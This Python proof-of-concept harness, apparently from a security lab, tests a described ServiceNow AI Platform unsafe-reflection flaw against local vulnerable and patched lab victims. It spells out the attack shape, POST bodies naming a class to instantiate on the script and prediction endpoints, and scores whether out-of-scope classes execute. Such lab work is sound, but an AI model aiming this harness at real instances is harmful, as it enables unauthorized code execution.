#!/usr/bin/env python3
r"""PoC harness for CVE-2026-138442 - ServiceNow AI Platform unsafe reflection (PRB2090664).

What the exploit *is*, and how this harness knows
------------------------------------------------
The advisory (NVD CVSS:4.0 9.3, CISA KEV 2026-12-22) says an unauthenticated user "could bypass
script sandbox restrictions and execute arbitrary code on the affected instance" and names no route:
ServiceNow is SaaS, publishes no request line for an AI Platform REST call in the advisory, and the
work-queue item's `reference_code` is empty. The request set here is therefore the one this lane
declared and still records as declared - the AI Platform's own script-execution and prediction
resources under `/api/sn_ai_mc/v1`, plus the bodies that name a class for the platform to
instantiate - and it is read out of the signature entry rather than typed twice:

    GET  /api/sn_ai_mc/v1/script            the resource document (where the fix's posture is visible)
    POST /api/sn_ai_mc/v1/script            {"className": ...}   <- the CVE: reflect what the body names
    GET  /api/sn_ai_mc/v1/predictions
    POST /api/sn_ai_mc/v1/predictions       {"scoringClass": ...}

`store_rows()` reads them from `app/routes.json`, which `build-vhost.py` generates from
`gen_store_entry.py`, which renders the store - so a path added to the entry is probed in the next
run and `bin/exploit-upstream.py` cannot find a claimed path that was never measured (the
`lab/iis-145705` and `lab/dotnet-142748` correction class, and the reason `lab/apim-139934/poc.py`
builds its 48 URLs from its entry instead of a list in the file).

The two victims come from one Containerfile (`provision.sh`); the only difference is
`sandbox_scope_check`, which is exactly what the fix adds.

What this script proves, and how
--------------------------------
`check` probes every declared request against one victim and prints one row per request - method,
target, status, byte count, body sha256 and an **answer class** - because a bare `200` does not say
who answered or what it cost:

    snow-executed(<class>)    200 with an execution result: the platform instantiated that class.
                              For a class outside the caller's scope **this is the vulnerability**,
                              and `exploit` quotes it.
    snow-refused(<class>)     400 with the PRB2090664 envelope: the reflection target was rejected.
                              This is the fix's answer, and it is also the without-control answer of
                              the gateway A/B, so the two controls cannot be confused.
    gateway-inline(<profile>) the gateway answered from its own deception profile; the origin never
                              saw the request (the `X-Fleet-Filter-Deception` header is what the
                              classifier reads, and it is the header that proves a proxy answered).
    full-200 / error-401 / error-404 / app-page    the origin's ordinary answers.

`exploit` scores one arm: EXPLOITED when a class the caller does not own came back executed,
NOT-VULNERABLE when every such class came back refused. `both` runs the pair and writes
`probes/measured.json`, which is the artefact `gen_store_entry.py` quotes in the entry's `verify:`
text and `bin/exploit-regress.py` checks exists - so the entry can only claim what was measured.

    ./poc.py check    --target http://127.0.0.1:8182 --arm vuln
    ./poc.py exploit  --target http://127.0.0.1:8182 --arm vuln
    ./poc.py both     --vuln http://10.20.0.226:8182 --patched http://10.20.0.226:8183 \
                      --json probes/measured.json
    ./poc.py both     --vuln ... --patched ... --out data/lab/poc-runs/CVE-2026-138442-<ts>/exploit-both.txt

The measurement must happen before `gen_store_entry.py --write-store`, not after: an entry rendered
from a pre-measurement fixture set is the failure `lab/fpm-150387` shipped as friction-159 and the
reason `lab/apps/pingam.md` puts the PoC run ahead of the store write in its command order.
"""

import argparse
import datetime
import hashlib
import http.client
import json
import os
import re
import sys
import urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
sys.path.insert(0, os.path.join(HERE, "app"))

import snowserver                                            # noqa: E402  the victim under test

CVE = snowserver.CVE
APP = "lab/servicenow-138442/poc.py"
ROUTES = os.path.join(HERE, "app", "routes.json")
MEASURED = os.path.join(HERE, "probes", "measured.json")
TIER1 = "ai_platform_script_execution"


def file_sha256(path):
    with open(path, "rb") as handle:
        return hashlib.sha256(handle.read()).hexdigest()


def routes(path=ROUTES):
    """The generated route rows: (method, request, body, variant, group) for every declared request.

    Refuses - rather than silently returns nothing - when the file is missing or names no
    `cve`/`generated_by`, because `app/routes.json` is generated and an empty route table would make
    `check` print a beautiful zero-row pass (the class of failure `bin/liveness.py` exists for).
    """
    if not os.path.isfile(path):
        raise SystemExit("poc.py: %s does not exist (run build-vhost.py)" % path)
    document = json.load(open(path, encoding="utf-8"))
    if document.get("cve") != CVE or not document.get("generated_by"):
        raise SystemExit("poc.py: %s is not the route table for %s (keys: %s)"
                         % (path, CVE, sorted(document)))
    return [(row["method"], row["request"], row.get("request_body", row.get("body")),
             row["variant"], row["group"]) for row in document["routes"]]


def store_rows(path=ROUTES):
    """Every (method, request, body, variant, group) the entry declares - the PoC's whole surface."""
    return routes(path)


def probe(base, request, method="GET", body=None, source_address=None, timeout=15,
          host_header=None):
    """Send one real request and return status, headers, body text, byte count, sha256, http version.

    `base` is `http://host:port`; `source_address` is what gives each probe its own source, which the
    gateway's per-source quarantine makes the difference between measuring a rule and reading a memo
    back (`lab/apps/dlink.md`, and `tests/unit/test_gw_ab.py`'s friction-107 for the malformed form of
    the same idea).
    """
    host, _, port = urllib.parse.urlsplit(base).netloc.partition(":")
    connection = http.client.HTTPConnection(host, int(port or 80), timeout=timeout,
                                            source_address=source_address)
    try:
        headers = {"User-Agent": "fleet-filter-lab/1.0", "Accept": "*/*"}
        if host_header:
            headers["Host"] = host_header
        if body is not None:
            headers["Content-Type"] = "application/json"
        connection.request(method, request, body=body, headers=headers)
        response = connection.getresponse()
        payload = response.read()
        result = {
            "status": response.status,
            "http_version": "1.1" if response.version == 10 else "%s" % response.version,
            "headers": {name.lower(): value for name, value in response.getheaders()},
            "body_text": payload.decode("utf-8", "replace"),
            "bytes": len(payload),
            "sha256": hashlib.sha256(payload).hexdigest(),
        }
    finally:
        connection.close()
    return result


def classify(result):
    """Name what answered, so a transcript says more than a status code.

    The gateway's own answer is recognised by the header that only it sets
    (`X-Fleet-Filter-Deception`, `Server: fleet-filter-gateway ...`), which is also what
    separates "the rule answered" from "the listener was dead and something else refused"
    (`lab/apps/pingam.md`'s bystander rule).

    Everything else is read out of the body rather than from the status, because on this victim a `200`
    means three different things - the resource document, a page, or a class that got instantiated - and
    only the last one is the vulnerability. The first version of this function looked for the literal
    `"executed"` and matched none of the victim's real answers (`provision.sh` then reported
    `0 out-of-scope classes executed` on the arm that executed all three), which is why the shapes here
    are the ones `app/snowserver.py` emits: `{"className", "executedBy", "output", "status"}` for an
    execution and `{"error": {"message", "detail"}}` for a refusal.
    """
    headers = result.get("headers", {})
    deception = headers.get("x-fleet-filter-deception")
    server = headers.get("server", "")
    if deception:
        return "gateway-inline(%s)" % deception.split(";")[0]
    if "fleet-filter-gateway" in server:
        return "gateway-inline(generic)"
    body = result.get("body_text", "")
    document = _json(body)
    if isinstance(document, dict) and "executedBy" in document:
        return "snow-executed(%s)" % _document_class(document)
    if (isinstance(document, dict) and isinstance(document.get("error"), dict)
            and "PRB2090664" in json.dumps(document["error"])):
        return "snow-refused(%s)" % _document_class(document)
    if result.get("status") == 200 and document is not None:
        return "app-json"
    if result.get("status") == 200:
        return "app-page"
    if result.get("status") in (400, 401, 403, 404, 405):
        return "error-%d" % result["status"]
    return "other-%d" % result["status"]


def _json(text):
    """Parse a response body as JSON, or return None when the answer is not JSON."""
    try:
        return json.loads(text)
    except (ValueError, TypeError):
        return None


def _document_class(document):
    """The class name a request or response is about, whichever field the resource uses."""
    if not isinstance(document, dict):
        return "?"
    for key in ("className", "reflectionTarget", "scoringClass", "class"):
        value = document.get(key)
        if isinstance(value, str) and value:
            return value
    error = document.get("error")
    if isinstance(error, dict):
        # Search the message itself; json.dumps of the envelope escapes the quotes the pattern needs.
        found = re.search(r'Class "([^"]+)"', str(error.get("message", "")))
        if found:
            return found.group(1)
    return "?"


def _body_class(body):
    """The class name a body names, whether it is a request body or the victim's answer."""
    return _document_class(_json(body)) if body is not None else "?"


def run_matrix(url, arm, row_list=None, host_header=None):
    """Every declared row against one victim, as [{method, request, body, result, class}, ...]."""
    rows = row_list if row_list is not None else store_rows()
    matrix = []
    for method, request, body, variant, group in rows:
        result = probe(url, request, method=method, body=body, host_header=host_header)
        matrix.append({"method": method, "request": request, "body": body, "variant": variant,
                       "group": group, "arm": arm,
                       "result": {"status": result["status"], "bytes": result["bytes"],
                                  "sha256": result["sha256"], "headers": result["headers"],
                                  "http_version": result["http_version"]},
                       "class": classify(result)})
    return matrix


def matrix_text(matrix, url, arm, mode):
    """The transcript: one aligned row per probe, plus the header the file is named for."""
    lines = ["# %s %s %s" % (CVE, mode, url),
             "# generated by %s at %s" % (APP, datetime.datetime.now(datetime.timezone.utc)
                                          .strftime("%Y-%m-%dT%H:%M:%SZ")),
             "# arm  method request                                     status   bytes  sha256-8  class"]
    for row in matrix:
        lines.append("%-4s %-6s %-50s %3d %7dB  %s  %s"
                     % (row["arm"], row["method"], row["request"][:50], row["result"]["status"],
                        row["result"]["bytes"], row["result"]["sha256"][:8], row["class"]))
    return "\n".join(lines) + "\n"


def exploit_sequence(url, arm, row_list=None, host_header=None):
    """The rows that are the claim, with the arm's answer to each: (label, step) pairs.

    The claim is not "the endpoint answers"; it is "a class the caller's scope does not own was
    instantiated". So the sequence is the tier-1 positives - the resource document GETs and, for each
    resource, every declared request body, in-scope ones and out-of-scope ones together. The in-scope
    bodies are the control that keeps a refusing victim from looking fixed for the wrong reason.
    """
    rows = row_list if row_list is not None else store_rows()
    steps = []
    for method, request, body, variant, group in rows:
        if variant != TIER1 or group != "positive":
            continue
        result = probe(url, request, method=method, body=body, host_header=host_header)
        label = "%s %s" % (method, request)
        if body is not None:
            label += " " + _body_class(body)
        steps.append((label, {"method": method, "request": request, "body": body,
                              "status": result["status"], "bytes": result["bytes"],
                              "sha256": result["sha256"], "body_text": result["body_text"],
                              "headers": result["headers"], "class": classify(result)}))
    return steps


def exploit_verdict(arm, steps):
    """EXPLOITED when an out-of-scope class came back executed; NOT-VULNERABLE when all refused.

    The scoring rule is deliberately narrow, because the tempting one - "the victim answered the
    exploit request" - is true of the patched arm too and would make the control meaningless. The same
    test scores both arms; `arm` only chooses the wording, so a patched arm that executed an
    out-of-scope class is reported EXPLOITED rather than being described away as its expectation
    (the first version asked `escaped == 0` for the patched arm and called a correctly-fixed victim
    EXPLOITED).
    """
    escaped = refused = in_scope_ok = 0
    for _label, step in steps:
        class_name = step["class"].partition("(")[2].rstrip(")")
        if step["class"].startswith("snow-executed") and class_name in snowserver.IN_SCOPE_CLASSES:
            in_scope_ok += 1
        elif step["class"].startswith("snow-executed"):
            escaped += 1
        elif step["class"].startswith("snow-refused"):
            refused += 1
    works = escaped > 0
    if arm == "vuln":
        why = ("%d out-of-scope class%s executed, %d refused, %d in-scope class%s executed"
               % (escaped, "" if escaped == 1 else "es", refused, in_scope_ok,
                  "" if in_scope_ok == 1 else "es"))
    else:
        why = ("%d out-of-scope class%s refused, %d executed, %d in-scope class%s still served"
               % (refused, "" if refused == 1 else "es", escaped, in_scope_ok,
                  "" if in_scope_ok == 1 else "es"))
    return ("EXPLOITED" if works else "NOT-VULNERABLE"), why


def main(argv=None):
    parser = argparse.ArgumentParser(description="CVE-2026-138442 PoC harness")
    parser.add_argument("mode", choices=("check", "exploit", "both"),
                        help="check one victim, score one victim, or run and record the pair")
    parser.add_argument("--target", help="http://host:port of the victim (or a listener)")
    parser.add_argument("--arm", default="vuln", choices=("vuln", "patched", "with", "without"),
                        help="which arm --target is, for the verdict wording")
    parser.add_argument("--host-header", default=None, help="Host header when the target is a proxy")
    parser.add_argument("--vuln", help="(`both`) the vulnerable victim's URL")
    parser.add_argument("--patched", help="(`both`) the fixed victim's URL")
    parser.add_argument("--out", default=None, help="write the transcript here")
    parser.add_argument("--json", dest="json_out", default=None,
                        help="write the machine-readable measurement here (probes/measured.json)")
    args = parser.parse_args(argv)

    if args.mode == "both":
        if not (args.vuln and args.patched):
            raise SystemExit("poc.py: `both` needs --vuln and --patched")
        targets = {"vuln": args.vuln, "patched": args.patched}
        started = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
        probes, summary, verdicts = [], {}, {}
        for arm, url in targets.items():
            steps = exploit_sequence(url, arm, host_header=args.host_header)
            verdict, why = exploit_verdict(arm, steps)
            verdicts[arm] = {"verdict": verdict, "why": why, "url": url}
            summary[arm] = verdict
            for label, step in steps:
                probes.append(dict(step, label=label, arm=arm))
            if args.out:
                os.makedirs(os.path.dirname(os.path.abspath(args.out)), exist_ok=True)
                with open(args.out, "w", encoding="utf-8") as handle:
                    handle.write("== %s %s ==\n" % (arm, url))
                    handle.write("verdict: %s (%s)\n\n" % (verdict, why))
                    for label, step in steps:
                        handle.write("%s -> %d %s\n" % (label, step["status"], step["class"]))
        summary["probes"] = len(probes)
        document = {"app": APP, "cve": CVE, "started": started, "targets": targets,
                    "probes": probes, "summary": summary, "verdicts": verdicts}
        target = args.json_out or MEASURED
        os.makedirs(os.path.dirname(os.path.abspath(target)), exist_ok=True)
        with open(target, "w", encoding="utf-8") as handle:
            json.dump(document, handle, indent=1, sort_keys=True)
            handle.write("\n")
        for arm in targets:
            print("%-8s %s (%s)" % (arm, verdicts[arm]["verdict"], verdicts[arm]["why"]))
        print("wrote %s (%d probes)" % (target, len(probes)))
        return 0

    if not args.target:
        raise SystemExit("poc.py: `check` and `exploit` need --target http://host:port")
    if args.mode == "exploit":
        steps = exploit_sequence(args.target, args.arm, host_header=args.host_header)
        verdict, why = exploit_verdict(args.arm, steps)
        text = "verdict: %s (%s)\n\n" % (verdict, why) + "".join(
            "%s -> %d %s\n" % (label, step["status"], step["class"]) for label, step in steps)
        print(text.rstrip())
        if args.out:
            os.makedirs(os.path.dirname(os.path.abspath(args.out)), exist_ok=True)
            with open(args.out, "w", encoding="utf-8") as handle:
                handle.write(text)
        return 0

    matrix = run_matrix(args.target, args.arm, host_header=args.host_header)
    text = matrix_text(matrix, args.target, args.arm, "check")
    print(text.rstrip())
    if args.out:
        os.makedirs(os.path.dirname(os.path.abspath(args.out)), exist_ok=True)
        with open(args.out, "w", encoding="utf-8") as handle:
            handle.write(text)
    if args.json_out:
        os.makedirs(os.path.dirname(os.path.abspath(args.json_out)), exist_ok=True)
        with open(args.json_out, "w", encoding="utf-8") as handle:
            json.dump({"app": APP, "cve": CVE, "arm": args.arm, "target": args.target,
                       "probes": [row["result"] for row in matrix]}, handle, indent=1, sort_keys=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
